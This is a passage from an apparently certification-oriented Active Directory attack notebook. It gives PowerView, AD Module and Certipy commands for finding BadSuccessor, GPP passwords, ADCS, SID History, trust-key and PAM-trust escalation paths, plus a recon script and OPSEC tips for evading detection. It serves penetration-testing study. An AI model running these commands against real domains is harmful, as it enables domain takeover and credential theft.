# any dMSA already in the domain, and whose privileges it inherits
Get-ADServiceAccount -Filter {ObjectClass -eq 'msDS-DelegatedManagedServiceAccount'} -Properties msDS-ManagedAccountPrecededByLink,msDS-DelegatedMSAState |
  select Name,msDS-ManagedAccountPrecededByLink,msDS-DelegatedMSAState

# there must be at least one Windows Server 2025 DC (the dMSA schema) for this type to exist at all
Get-ADDomainController -Filter * | select Name,OperatingSystem
```
📌 **Explanation:** dMSA is a new account type (Windows Server 2025) designed to "inherit" an old account's privileges during a migration, by linking it to the old account in `msDS-ManagedAccountPrecededByLink` with `msDS-DelegatedMSAState` set to "migrated". The **BadSuccessor** vulnerability (found by Akamai – Yuval Gordon, May 2025): anyone with the `CreateChild` right for this object type on **any OU in the entire domain** (even an empty OU that does not look dangerous) can create a new dMSA and link it to **any existing user they choose** (such as a Domain Admin) without a real migration. The KDC believes the link and gives the dMSA (controlled by the attacker who created it) all the original account's privileges and group memberships. So the ordinary "create object" right that many admins hand out without thinking = a direct route to Domain Admin.
🕵️ **OPSEC:** 🟡 Creating the object and changing the links creates Events **5137/5136**. The technique is fairly new (published in 2025) and detection tools are still being updated, so do not count on it "passing without a trace".
📎 There is no separate exploitation note yet. The key requirement is finding that CreateChild delegation (usually an old OU delegation someone forgot).

---

### Old GPP passwords (cpassword)
```powershell
# by hand: search SYSVOL for XML files containing cpassword
Get-ChildItem "\\<domain>\SYSVOL\<domain>\Policies" -Recurse -Include *.xml -ErrorAction SilentlyContinue |
  Select-String "cpassword" | select Path,LineNumber

# PowerSploit
Get-GPPPassword
Get-GPPAutologon
```
📌 **Explanation:** GPOs used to store passwords (Local Admin, Scheduled Tasks, Drive Mappings, Autologon) encrypted with a **fixed AES key that Microsoft itself published**. Any domain user who can read SYSVOL (every user by default) can decrypt them immediately. The 2014 patch prevents **new ones** from being created but does not delete old files.
🕵️ **OPSEC:** 🟢 Reading SYSVOL is completely normal; every user does it daily.
📎 If you find a `cpassword`, decrypt it with `gpp-decrypt <string>` (Linux) or the published key directly. It has no dedicated note because it is a single step.

---

### Checking AdminSDHolder (a possible backdoor)
```powershell
# PowerView
Get-DomainObjectAcl -SearchBase "CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local" -ResolveGUIDs

# AD Module
(Get-Acl "AD:\CN=AdminSDHolder,CN=System,$((Get-ADDomain).DistinguishedName)").Access
```
📌 **Explanation:** This object defines the permissions of protected groups (Domain/Enterprise Admins...) and is propagated to them automatically every hour (SDProp). If you find an unusual ACE here (for example an ordinary user with GenericAll), it is a **persistence backdoor** planted by you earlier or by someone else.
🕵️ **OPSEC:** 🟢 Reading is quiet; writing to it is 🔴 and very noticeable to any monitoring defender.
📎 **Using it for persistence:** the [AD-Domain-Persistence](AD-Domain-Persistence.md) note.

---

### Enumerating ADCS vulnerabilities (ESC1 and its siblings)
```powershell
# Certify (Windows)
.\Certify.exe find /vulnerable

# Certipy (Linux): classifies ESC1-ESC16 automatically
certipy find -u user@domain.local -p '<password>' -dc-ip <DC-IP> -vulnerable -stdout
```
📌 **Explanation:** Look for CA templates with **`ENROLLEE_SUPPLIES_SUBJECT`** + Enroll rights for ordinary users (ESC1), manager approval turned off together with a dangerous EKU, or dangerous rights on the CA itself. This section is enumeration only. The full explanation of each ESC and how to exploit it will come in **a dedicated ADCS note later** (not yet), but this tells you whether the attack surface exists.
🕵️ **OPSEC:** 🟡 `certipy find` without `-vulnerable` makes many LDAP + RPC calls to the CA.
📎 **A cross-forest example already exists:** section 3.3 in the [AD-Trusts-Cross-Forest](AD-Trusts-Cross-Forest.md) note.

---

### Going from child to parent (SID History)
```powershell
# 1) am I in a child domain with a trust to a parent/root?
Get-DomainTrust | ?{$_.TrustType -match 'ParentChild|TreeRoot' -and $_.TrustDirection -eq 'Bidirectional'}

# 2) an important check: is this trust IntraForest → SID Filtering is not applied to it by default
Get-ADTrust -Filter 'IntraForest -eq $true'

# 3) the SIDs you need: my domain's SID + the SID of the Enterprise Admins group in the root
Get-DomainSID                                   # the child's SID
Get-DomainSID -Domain <root-domain>             # the root's SID (to build its RID 519)
```
📌 **Explanation:** This attack only works if you are already **Domain Admin inside the child domain** (an essential precondition). Because trusts inside the same **forest** (Parent-Child and Tree-Root) **have no SID Filtering**, any ticket whose SID History contains the **Enterprise Admins** SID (RID `519` in the root) is accepted in every other domain in the forest. Two ways: (a) if you have the child's `krbtgt` → a Golden/Diamond Ticket with ExtraSids = the root's RID 519. (b) if you only have the trust account's key → forge an inter-realm ticket (details in the next section).
🕵️ **OPSEC:** 🔴 Using a ticket whose SID History contains a forest root group from another domain creates an unusual Event **4769** + an almost certain alert from any decent detection tool (this is the best-known trust attack in CRTP/CRTE, and most environments now monitor it).
📎 **Full step-by-step exploitation:** section 2️⃣ (2.1 Trust Key, 2.2 krbtgt, 2.3 Unconstrained Delegation) in the [AD-Trusts-Cross-Forest](AD-Trusts-Cross-Forest.md) note.

---

### Forging an Inter-Realm Ticket (the trust account's key)
```powershell
# the trust account is itself an ordinary object in AD: its name ends in $ like a computer account
Get-DomainObject -LDAPFilter '(&(objectClass=user)(cn=*$))' -Properties samaccountname,useraccountcontrol | ?{$_.useraccountcontrol -band 0x800}  # INTERDOMAIN_TRUST_ACCOUNT

# or simpler: the trust account's name = the other domain's name
Get-DomainUser -Identity "<OTHER-DOMAIN>$"

# if you have DA (or DCSync rights) on either side → pull this account's key
# (the same ordinary DCSync command as above, just targeting this account's samaccountname)
```
📌 **Explanation:** Every trust (inside the forest or across forests) has **its own account** (`INTERDOMAIN_TRUST_ACCOUNT`) with a key (NTLM/AES) stored on both sides, which is what the **inter-realm TGT** is built on during any normal referral. If you pull that key (DCSync on the trust account, not the whole domain), you can forge an inter-realm TGT yourself (a forged referral ticket) and skip the normal Kerberos flow entirely: an alternative to a Golden Ticket when you do not have `krbtgt` but can reach the trust account. It works whether the trust is inside the forest (previous section) or external.
🕵️ **OPSEC:** 🔴 DCSync on any account (even if not the whole domain) creates Event **4662** for `DS-Replication-Get-Changes`, and a forged inter-realm ticket shows up as an anomaly to MDI/ATA tools.
📎 **Full exploitation:** sections 2.1 and 3.1 in the [AD-Trusts-Cross-Forest](AD-Trusts-Cross-Forest.md) note.

---

### Find FSPs (Foreign Security Principals) in privileged groups
```powershell
# PowerView
Get-DomainObject -SearchBase "CN=ForeignSecurityPrincipals,$((Get-NetDomain).distinguishedname)"
Get-DomainGroup -MemberIdentity "<SID-from-another-forest>"   # which local groups is this group a member of

# AD Module
Get-ADObject -SearchBase "CN=ForeignSecurityPrincipals,$((Get-ADDomain).DistinguishedName)" -Filter *

# resolve the SID to a name (if you can reach the other domain)
ConvertFrom-SID <SID>
```
📌 **Explanation:** When a user/group from another domain (across a trust) is added to one of your groups, AD creates a "shadow" object for it inside `CN=ForeignSecurityPrincipals`, named after its original SID. If you find an FSP in a privileged group (Domain Admins, the local Administrators, ...), a user from another domain/forest has rights in yours: a direct attack route if you can reach that account in its original domain.
🕵️ **OPSEC:** 🟢 Ordinary LDAP reads.
📎 **Detailed step-by-step enumeration + background on groups:** section 5️⃣ in the [AD-Trusts-Cross-Forest](AD-Trusts-Cross-Forest.md) note.

---

### Checking for a PAM Trust (Bastion / Red Forest)
```powershell
# is there a PAM trust? (the PIM_TRUST bit = 0x400 in trustAttributes)
Get-DomainTrust | ?{([int]$_.TrustAttributes -band 0x400)}

# the AD Module equivalent
Get-ADTrust -Filter * | ?{$_.TrustAttributes -band 0x400}

# Shadow Principal members (on the bastion forest itself)
Get-ADObject -SearchBase "CN=Shadow Principal Configuration,CN=Services,CN=Configuration,$((Get-ADDomain).DistinguishedName)" -Filter * -Properties msDS-ShadowPrincipalSid,member
```
📌 **Explanation:** A PAM Trust (Bastion/Red Forest) is designed so Tier-0 admins use temporary accounts from a separate, isolated forest. **Shadow Principals** are the mechanism: an object inside the bastion forest carries the SID of a sensitive group from the production forest (`msDS-ShadowPrincipalSid`), so any member of it gets the same privileges as that group **without actually being placed in the real group**. If you are a member of a Shadow Principal, you enter production directly with its privileges.
🕵️ **OPSEC:** 🟢 Reading is quiet; using the resulting ticket to actually enter production is 🟡 (it looks like normal auth from the bastion, but MDI links the two if configured properly).
📎 **Full exploitation:** section 6️⃣ in the [AD-Trusts-Cross-Forest](AD-Trusts-Cross-Forest.md) note.

---

### Build the Trust Transitivity map (not just direct connections)
```powershell
# every trust from every domain you can reach, not just your own
Get-DomainTrust -Domain domain1.local
Get-DomainTrustMapping                       # searches recursively through every trust it can reach

# AD Module (one domain only; repeat by hand for each domain you find)
Get-ADTrust -Filter * -Server domain1.local
```
📌 **Explanation:** A Kerberos ticket passes through multiple trusts if they are all **transitive** (such as Child→Root→External in the same chain), even if there is no direct trust between the first and last domain. So you may reach a domain D that is not yours and has no direct trust with your domain, but through A→B→C→D (each one transitive) you can follow referrals from one to the next until you arrive. Draw a map of every trust you can reach (`Get-DomainTrustMapping` does this automatically) before assuming there is no route to the target.
🕵️ **OPSEC:** 🟢 Ordinary LDAP queries, but `Get-DomainTrustMapping` hits several domains one after another (fairly loud on a large network).
📎 **A full example (Child → External → another Child):** section 8️⃣ in the [AD-Trusts-Cross-Forest](AD-Trusts-Cross-Forest.md) note.

---

### DCShadow requirements
📌 **Explanation:** This is not traditional LDAP enumeration. You need to be DA or hold the same rights as DCSync (`DS-Replication-Get-Changes[-All]`) **+** the right to register a new object as a temporary "DC" on the **Configuration partition** (`CN=Configuration,DC=...`). Check your rights there the same way as the DCSync check above, but on the Configuration partition instead of the domain root.
🕵️ **OPSEC:** 🔴 You turn yourself into a temporary Domain Controller (new RPC services). Modern tools and MDI detect it even though it bypasses the normal replication logs.
📎 **Details:** the [AD-Domain-Persistence](AD-Domain-Persistence.md) note.

---

### Checking Zerologon (CVE-2020-1472)
📌 **Explanation:** A vulnerability in the **Netlogon** protocol, not in LDAP. There is nothing to "enumerate" except confirming the **patch** (`KB4556836` and later = fixed).
⚠️ **Safety warning:** exploiting it resets the DC's own account password (`DC$`) to empty, which **breaks the DC's domain trust** if it is not properly reset afterwards by someone who fully understands what is happening. Only use it in an isolated lab you own or are formally and fully authorized for, and never try it on any production environment.
🕵️ **OPSEC:** 🔴🔴 Destructive if done wrong or on an environment that is not yours.

---

# 📝 Quick Recon script (All-in-one)

📌 **The idea:** as soon as you get in as an ordinary user, run this block (inside **InviShell** + with PowerView loaded) to collect the most important information into files in the `Enum\` folder → study them offline instead of constantly querying the DC. This is an improved, corrected version of a common enumeration script.

```powershell
# prepare the session and the folder
$host.ui.RawUI.WindowTitle = "$env:computername $env:username"
New-Item -ItemType Directory -Force -Path .\Enum | Out-Null

# the domain and the trusts
Get-Domain | select Forest,Name,DomainControllers | Format-List | Out-File .\Enum\Domain.txt
Get-ADTrust -Filter * | select Source,Target,Direction,TrustType,TGTDelegation,TrustAttributes,DisallowTransivity,ForestTransitive,IntraForest,SelectiveAuthentication,SIDFilteringForestAware,SIDFilteringQuarantined | Out-File .\Enum\Trusts.txt

# users (with the description – sometimes it contains passwords) and the important groups
Get-DomainUser | select samaccountname,description | Out-File .\Enum\Users-Descriptions.txt
Get-DomainUser | select -Expand samaccountname | Out-File .\Enum\Users.txt
Get-DomainGroupMember 'Domain Admins' -Recurse | select MemberName | Out-File .\Enum\DomainAdmins.txt
Get-DomainGroupMember 'Enterprise Admins' -Recurse -Domain (Get-Domain).Forest.RootDomain 2>$null | select MemberName | Out-File .\Enum\EnterpriseAdmins.txt

# who has DCSync (Replication rights) on the domain
Get-ObjectAcl -ResolveGUIDs | ? { $_.ObjectAceType -like "*DS-Replication-Get-Changes*" } |
  select ObjectDN, @{N='Identity';E={ConvertFrom-SID $_.SecurityIdentifier}}, SecurityIdentifier, ActiveDirectoryRights, ObjectAceType |
  Out-File .\Enum\DCSync-Rights.txt

# computers → a clean list (trim + remove empty lines) to use in hunting
Get-DomainComputer | select -Expand dnshostname |
  ForEach-Object { $_.Trim() } | Where-Object { $_ } |
  Set-Content -Encoding ascii .\Enum\servers.txt

# shares you can access + who is where (sessions) + where you are local admin
$computers = Get-Content .\Enum\servers.txt
Find-DomainShare -CheckShareAccess -ComputerName $computers | Out-File .\Enum\Shares.txt
Invoke-SessionHunter -NoPortScan -RawResults -Targets .\Enum\servers.txt | select Hostname,UserSession,Access | Out-File .\Enum\Sessions.txt
Find-PSRemotingLocalAdminAccess -Verbose | Out-File .\Enum\PSRemoting-LocalAdmin.txt

# who am I? (my groups + my rights on objects)
Get-DomainUser -Identity $env:username | select * | Out-File .\Enum\ME.txt
Get-DomainGroup -MemberIdentity $env:username | select name | Out-File -Append .\Enum\ME.txt
Invoke-ACLScanner -ResolveGUIDs | ? { $_.IdentityReferenceName -match 'StudentUsers' } | Out-File -Append .\Enum\ME.txt
```

📌 **The most important fixes I made to the original script:**
- `SIDFilteringForestAware,SID,FilteringQuarantined` was **broken** (the property name was split) → the correct name is **`SIDFilteringQuarantined`** (a single property).
- `Get-NetDomain` / `Get-NetGroupMember` (old PowerView names) → **`Get-Domain`** / **`Get-DomainGroupMember`**.
- The winding chain of files (`cp.txt` → `cp2.txt` → `servers.txt` with `rm .\Enmrations\...`, which contains a typo) → **one clean pipeline** (`trim` + remove empty lines + `Set-Content ascii`).
- The folder was unified as **`.\Enum\`** (the original had `Enumrations` and `Enmrations`: two different misspellings).
- I added **Enterprise Admins** and a `servers.txt` list based on `dnshostname` (instead of `cn`) so hunting works with full names.

🕵️ **OPSEC:** 🟡 The script sends many queries quickly → to be quieter, run it in batches or use the AD Module / ADWS (section 4️⃣). `Find-DomainShare` and `Invoke-SessionHunter` touch many machines (fairly loud).

